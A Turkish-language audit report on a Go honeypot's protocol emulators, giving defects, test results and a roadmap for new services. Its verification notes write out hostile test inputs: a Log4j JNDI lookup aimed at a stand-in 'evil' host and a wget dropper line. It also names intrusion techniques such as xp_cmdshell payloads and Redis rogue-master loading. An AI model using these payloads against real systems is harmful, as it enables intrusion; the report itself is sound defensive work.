| D-50 | Orta | `tcp/mssql.go:147-191`, `212-231` | TDS paket başlığındaki status (EOM) biti yok sayılıyor. 4096 bayttan uzun SQL batch'leri (base64 PowerShell içeren `xp_cmdshell` tipik örnek) parça parça loglanıyor ve her parçaya ayrı yanıt verildiği için protokol senkronu bozuluyor. Paket başına 10 sn deadline etkileşimli oturumları düşürüyor. | EOM gelene kadar mesaj birleştirilsin (toplam sınır ör. 1 MB). Oturum idle süresi 300 sn olsun. | S-M |
| D-51 | Orta | `tcp/mssql.go:129-191` | Boş olmayan her kullanıcı adı ilk denemede kabul ediliyor. Bu diğer servislerle tutarsız; brute-force araçları ilk başarıda durduğu için yalnızca tek bir kimlik bilgisi yakalanıyor. SSPI/NTLM (fIntSecurity) girişleri boş kullanıcı olarak düşüyor. `xp_cmdshell`, `sp_OACreate` ve CLR (`0x4D5A...`) içeriğinden URL ya da payload çıkarılmıyor. RPC (0x03, `sp_executesql`) parametreleri loglanmıyor. | Ortak "N. denemede kabul" politikası uygulansın. SSPI için NTLM yakalama (D-32). Sorgu içinden URL ve hex-PE çıkarımı yapılıp `captured_payload` üretilsin. RPC adı ve parametreleri loglansın. | M |
| D-52 | Düşük | `tcp/mssql.go:570-575`, `176`, `424` | `truncate` bayt bazlı çalıştığı için UTF-8 karakterleri ortadan bölüyor. Hostname `WIN-SRV2019` sabit kodlanmış (profilden bağımsız). UDP 1434 SQL Browser yok. | Rune bazlı kesme; persona'dan hostname. Browser servisi Bölüm 5'te. | S |

### 2.12 DNS (`udp/dns.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-53 | Orta | `udp/dns.go:55-71`; `services/base.go:473-475` | Her datagram yanıtlanıyor; QR=1 olan yanıt paketleri ve bozuk paketler de dahil. Kaynak adresi sahte olduğunda iki yansıtıcı arasında ping-pong döngüsü kurulabilir. Hız sınırı yok (D-03). | QR=1, opcode≠0, QDCOUNT≠1 ve bozuk paketler sessizce düşürülsün. IP başına yanıt sınırı (RRL) eklensin. | S |
| D-54 | Orta | `udp/dns.go:70`, `120-163` | Tüm sorgulara AA ve RA bayraklarıyla REFUSED dönülüyor. DC'nin kendi bölgesi (`corp.local`, `_ldap._tcp.dc._msdcs.corp.local` SRV) bile reddediliyor. TCP/53 yok; Windows DNS TCP'den de dinler. | Persona bölgesi için yetkili kayıtlar (SOA, NS, A ve DC SRV'leri) dönülsün. Yinelemeli sorgulara REFUSED, `version.bind` için Microsoft DNS davranışı uygulansın. TCP/53 eklensin. | M |

### 2.13 LLMNR / NBT-NS (`udp/llmnr.go`, `udp/nbtnns.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-55 | Yüksek | `udp/llmnr.go:56-78`, `102-149`; `udp/nbtnns.go:56-98`, `129-169` | Sorulan her isme A kaydı dönülüyor (Responder davranışı). LAN (macvlan) modunda NBT-NS broadcast'leri `0.0.0.0:137` soketine ulaştığı için üretim istemcilerinin isim çözümlemesi zehirlenebilir. Config'teki `host: 0.0.0.0` nedeniyle cevap 127.0.0.1 oluyor; bu da istemcileri kendine yönlendirerek fallback çözümlemeyi bozuyor. AAAA sorgusuna A cevabı dönülüyor; yanıt paketleri ve NBT kayıt/serbest bırakma (opcode 5/6) paketleri de yanıtlanıyor. | Varsayılan davranış yalnızca persona hostname'ine (`profile.SMB.Hostname`, `<00>/<20>`) cevap vermek olsun, diğer isimler sadece loglansın. Gerçek arayüz IP'si kullanılsın (`HONEYPOT_LAN_IP`). QR=1 ve opcode≠0 paketleri düşürülsün; tip uyumsuzluğunda boş yanıt dönülsün. "Poison" modu açıkça opt-in olmalı. | S |
| D-56 | Orta | `udp/llmnr.go:27-29`; `services/base.go:372` | LLMNR multicast grubuna (224.0.0.252, ff02::1:3) katılınmıyor; `ListenUDP` yalnızca unicast alıyor. Gerçek LLMNR sorguları pratikte hiç gelmiyor, servis işlevsiz. | `net.ListenMulticastUDP` ya da `ipv4.PacketConn.JoinGroup` kullanın; yanıt unicast gönderilsin. D-55 düzeltilmeden etkinleştirilmemeli. | S-M |
| D-57 | Düşük | `udp/nbtnns.go:187-194`; `tcp/ssh.go:345` | NBSTAT yanıtındaki hostname ve domain sabit kodlanmış. MAC OUI `00:15:5d` (Hyper-V) iken `systeminfo` "VMware" diyor. DC rolüne uygun `<1C>/<1B>` adları yok. | Persona'dan üretilsin; VM vendor ile MAC OUI uyumlu olsun. | S |

### 2.14 Profil ve persona tutarlılığı

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-58 | Orta | `profiles/profiles.go:10-13,138-178`; `tcp/mssql.go:176,424`; `tcp/winrm.go:136`; `udp/nbtnns.go:187-188`; `tcp/rdp.go:21-31`, `tcp/rpc.go:19-29`, `tcp/ldaps.go:19-29`, `udp/dns.go:19-29` | RDP, RPC, LDAPS, DNS, LLMNR, NBT-NS ve MSSQL profil almıyor; kimlik değerleri sabit kodlanmış. Profilde hostname değişirse servisler birbiriyle çelişiyor. Windows profilinde FortiGate HTTP ve TTL 128 bir arada (D-25). Linux profilindeki `SMB` bloğu kullanılmıyor. | `Persona` yapısı tanımlansın (hostname, domain, dnsDomain, OS build/dil, rol, VM vendor/MAC, saat dilimi, kurulum tarihleri). Tüm factory'lere geçirilsin ve sabit kodlanmış değerler kaldırılsın. | M |

---

## 3. Doğrulama Notları

- Geçici test, `-overlay` ile `tcp` paketine enjekte edildi (dosya `$TMPDIR` altında; depoya bir şey eklenmedi, `git status` temiz). Sonuçlar:
  - `parseLdapMessage([0x30,0x88,ff×8,0x00])` → `panic: slice bounds out of range [10:9]` (D-43)
  - `parseSmb1SessionSetupIdentity` (40 bayt, wordCount=0) → `slice bounds out of range [:61]`; büyük parola uzunluğunda → `[65594:80]` (D-30)
  - `url.QueryUnescape("/x?q=${jndi:ldap://evil/a} 100%")` → `""`, `invalid URL escape "%"` (D-22)
  - `parseDownloadArgs("wget","http://1.2.3.4/a.sh; chmod ...")` → dosya adı `a.sh_` (D-12)
- Panikler `base.go:168-176`'daki `recover` tarafından yakalanıyor; süreç çökmüyor. Ancak ilgili olay kayboluyor ve log'a stack yerine kısa bir mesaj düşüyor.
- `go test -count=1 ./internal/services/...`: `services` ve `services/tcp` PASS, `services/udp` için test dosyası yok. `go vet ./internal/services/...`: temiz.

---

## 4. memory.md Maddelerinin Durumu

| memory.md maddesi | Durum | Kanıt / not |
|---|---|---|
| 1.4 FTP PASV veri soketi sızıntısı | Giderildi | `ftp.go:121-125` (defer Close), `ftp.go:76` (Accept için 15 sn deadline), `ftp.go:304-306` (yeni PASV'de eskisi kapatılıyor). Kalan: D-26 (NAT/port publish), D-29 (veri bağlantısı IP kontrolü). |
| 1.5 HTTP header'larında Log4j taraması | Giderildi (eksikle) | `http.go:370-374`'te tüm header'lar taranıyor. Kalan: Host hariç tutuluyor (D-24) ve `%` ile tüm tespit atlatılabiliyor (D-22). |
| 2.1 `HTTPProfile` ölü yapı | Hâlâ geçerli | `profiles.go:10-13` tanımlı ama `http.go`'da `profile.HTTP` kullanımı yok. Ek olarak `SSHProfile.LoginPrompt`, `PasswordPromptTemplate` ve `DeniedMessage` da hiçbir yerde kullanılmıyor (grep ile doğrulandı). D-58 persona işiyle birlikte ele alınmalı. |
| 2.2 SSH/Telnet kod tekrarı | Kısmen giderildi | `mock_shell.go` (path çözümleme, sahte dosya) ve `payload_fetch.go:runDownloadCommand` ortak. `executeMockCommand`, VFS ve oturum döngüsü hâlâ iki kopya ve birbirinden ayrışmış (D-17). |
| 3.1 İndirme boyut sınırı | Giderildi | `payload_fetch.go:25,136-142` (5 MB ve `LimitReader`), FTP STOR `ftp.go:421`. Kalan: toplam disk kotası ve dedup (D-05). Ayrıca d85b872 ile read-SSRF kapatılmış, tekrar yazılmadı. |
| 1.1, 1.2, 1.3, 1.6, 3.2 (DB indeks, pgxpool, oturum temizliği, TI AbuseScore, audit log) | Kapsam dışı | Protokol emülasyonu kapsamında değil, bu incelemede doğrulanmadı. İlgili sahiplerin kontrol etmesi gerekiyor. |
| Bölüm 4 fikirleri (MITRE etiketleme, Telegram uyarısı, pcap) | Kapsam dışı (kısmen ilgili) | Protokol tarafı için JA4/HASSH ve TTY kaydı önerileri Bölüm 5'te. |

---

## 5. Gerçekçilik İyileştirme Fikirleri (önceliklendirilmiş)

### P1: Mevcut servislerde en çok kazandıranlar (önce bunlar)

1. **Ortak NTLM motoru** (`internal/services/ntlm`): rastgele challenge, type2 üretimi, type3'ten NetNTLMv1/v2 hash çıkarımı (hashcat 5500/5600 formatı). SMB, RDP-CredSSP, WinRM, LDAP-SASL, MSSQL-SSPI ve HTTP `WWW-Authenticate: NTLM` bunu kullanır. Windows profilinin yakalama değerini büyük ölçüde artırır (D-32, D-38, D-41, D-45, D-51). Efor M.
2. **Persona katmanı**: tek bir yapıdan tüm banner'lar, hostname, OS build, dil, MAC/VM vendor ve rol (DC/üye) türetilsin. Rastgele ama kalıcı (seed'li) değerler üretilsin ki honeypot'lar birbirine benzemesin (D-15, D-25, D-47, D-57, D-58). Efor M.
3. **Ortak MockShell v2**: tokenizer (`;`, `&&`, `|`), `exec` kanalı, SCP/SFTP yakalama, BusyBox/Mirai applet emülasyonu, `echo -e` dropper yeniden inşası, genişletilmiş komutlar (`uname -m`, `nproc`, `free -m`, `cat /proc/cpuinfo`, `crontab`, `chmod`, `rm`, `./x` için "Segmentation fault" ya da sessiz başarı). TTY oturum kaydı (asciinema formatı) da eklensin (D-11, D-12, D-17, D-18). Efor M-L.
4. **SSH parmak izi**: kalıcı çoklu host key ve OpenSSH 8.9'a göre KEX/cipher/MAC sırası; istemci için HASSH loglama (D-14). Efor S-M.
5. **SMB oturum gerçekçiliği**: dialect seçimi, srvsvc share enum, doğru QUERY_DIRECTORY sonlandırma, WRITE yakalama (D-31, D-33). Efor L.
6. **Parmak izi telemetrisi**: TLS konuşan her servis için JA4 ve SNI, SSH için HASSH, HTTP için header sırası, RDP için `requestedProtocols`. Saldırgan araç ve aile tespitini kolaylaştırır. Efor S-M.

### P2: Eksik protokoller (saldırı hacmi ve yakalama değerine göre sıralı)

| Sıra | Protokol / port | Neden | Yakalanacak veri | Profil | Efor |
|---|---|---|---|---|---|
| 1 | **Redis 6379** | İnternette en çok taranan servislerden; cryptominer ve botnet yayılımı | `CONFIG SET dir/dbfilename` (cron/SSH key yazımı), `SLAVEOF` ve rogue-master `MODULE LOAD` (.so payload'ı rogue master'dan çekilip yakalanabilir), `EVAL` (CVE-2022-0543) | linux | M |
| 2 | **Docker Engine API 2375** | Kimliksiz API üzerinden miner deploy'u çok yaygın | `POST /containers/create` JSON'u (image, Cmd, Binds), `/images/create?fromImage=`, `exec` komutları; image adları IoC olarak kullanılabilir | linux | S-M |
| 3 | **Kerberos 88/464 (TCP/UDP)** | DC personası için tutarlılık şartı (D-47) | AS-REQ kullanıcı adı (enum/spray); pre-auth timestamp ile AS-REP roast girdisi (hashcat 7500/18200); `KDC_ERR_PREAUTH_REQUIRED` döngüsü | windows (DC) | M |
| 4 | **SMTP 25/587** | Open-relay testi, AUTH brute-force ve spam kampanyaları | `AUTH LOGIN/PLAIN` kimlik bilgileri, `MAIL FROM`/`RCPT TO`, ek dosyalar (payload olarak); relay asla gerçekleştirilmez | her ikisi (Postfix ya da Exchange personası) | M |
| 5 | **MySQL 3306 / PostgreSQL 5432** | MSSQL'den sonra en sık brute-force edilen veritabanları | MySQL `mysql_native_password` scramble (kırılabilir), PG cleartext ya da MD5/SCRAM; ardından sorgular (`SELECT ... INTO OUTFILE`, `COPY ... PROGRAM`) | linux | M |
| 6 | **VNC 5900** | Şifresiz ya da zayıf parolalı VNC taraması yaygın | RFB sürümü, DES challenge-response (sabit olmayan challenge ile kırılabilir), istemci adı | her ikisi | S |
| 7 | **Elasticsearch 9200 / Kibana 5601** | Veri sızdırma ve fidye notu kampanyaları | `_cat/indices`, `_search`, silme ve fidye notu indeksleri; Groovy/Painless RCE denemeleri | linux | S |
| 8 | **Kubernetes API 6443 / kubelet 10250** | Bulut miner kampanyaları | `/api/v1/pods` create gövdeleri, kubelet `/run`, `/exec` komutları | linux (cloud) | M |
| 9 | **SQL Browser UDP 1434** | nmap `ms-sql-info` ve MSSQL tutarlılığı | Instance sorguları. Dikkat: yalnızca küçük, tek yanıt (amplifikasyon olmamalı) | windows | S |
| 10 | **IMAP 143/993, POP3 110/995** | Exchange/Postfix personasını tamamlar | `LOGIN`/`AUTH` kimlik bilgileri | her ikisi | S |
| 11 | **HTTP personaları**: IIS+OWA (ProxyShell/ProxyNotShell yolları), Jenkins, GitLab, Confluence, Citrix NetScaler, Ivanti | FortiGate tek persona; gerçekçilik ve CVE kapsamı artar | Exploit gövdeleri, webshell yüklemeleri, NTLM (OWA) | profil başına | M (persona başına S) |
| 12 | **SIP 5060/UDP, MQTT 1883, Modbus 502** | Niş (VoIP fraud, IoT, ICS) | REGISTER/INVITE kimlikleri, MQTT CONNECT kimlikleri, Modbus fonksiyon kodları | yeni "iot/ics" profili | M |

Not: UDP tabanlı yeni servislerde (SNMP 161, Memcached 11211, NTP 123, SSDP 1900) yanıt verilmesi önerilmez. Bunlar klasik amplifikasyon vektörleri; ya yalnızca loglama yapılmalı ya da kaynak başına çok sıkı RRL uygulanmalı.

### P3: Orta vadeli

- **Yeni profiller**: `network_appliance` (FortiGate: TLS 443/10443, Fortinet tarzı sertifika, SSH, TTL 255), `windows_dc` ve `windows_member` ayrımı, `iot_router` (BusyBox telnet, ağırlıklı Mirai yakalama), `cloud_linux` (Redis, Docker, K8s).
- **Yakalanan dosyalarda sandbox'sız statik analiz**: ELF mimarisi, UPX tespiti, gömülü URL ve IP çıkarımı, YARA kuralları (çevrimdışı). MalwareBazaar sorgusu asenkron ve önbellekli olmalı (D-08).
- **Fuzz testleri**: binary parser'lar için `go test -fuzz` (SMB1/SMB2/NTLM/LDAP-BER/TDS/TPKT/DNS/NBNS). D-30 ve D-43 tipindeki hataları sistematik olarak yakalar. Efor S.
- **Protokol uyumluluk testleri**: CI'da gerçek istemcilerle duman testi (smbclient, ldapsearch, impacket `mssqlclient`/`smbclient.py`, `nmap -sV --script` seçili script'ler, xfreerdp `+auth-only`). Docker ortamı gerektirir.

---

## 6. Önerilen Sıralama (ilk iki sprint)

1. Sprint 1, dayanıklılık ve operasyonel güvenlik (çoğu S): D-55, D-01, D-02, D-21, D-13, D-19, D-27, D-03, D-53, D-22, D-30, D-43, D-05, D-10.
2. Sprint 2, yakalama kapsamı: D-32 ve ortak NTLM motoru, D-11, D-12, D-18 (MockShell v2), D-26, D-23, D-50, D-24.
3. Sonrası: gerçekçilik (D-31, D-38, D-49, D-44, D-58 persona) ve P2 servisleri (Redis ile Docker API'den başlanarak).
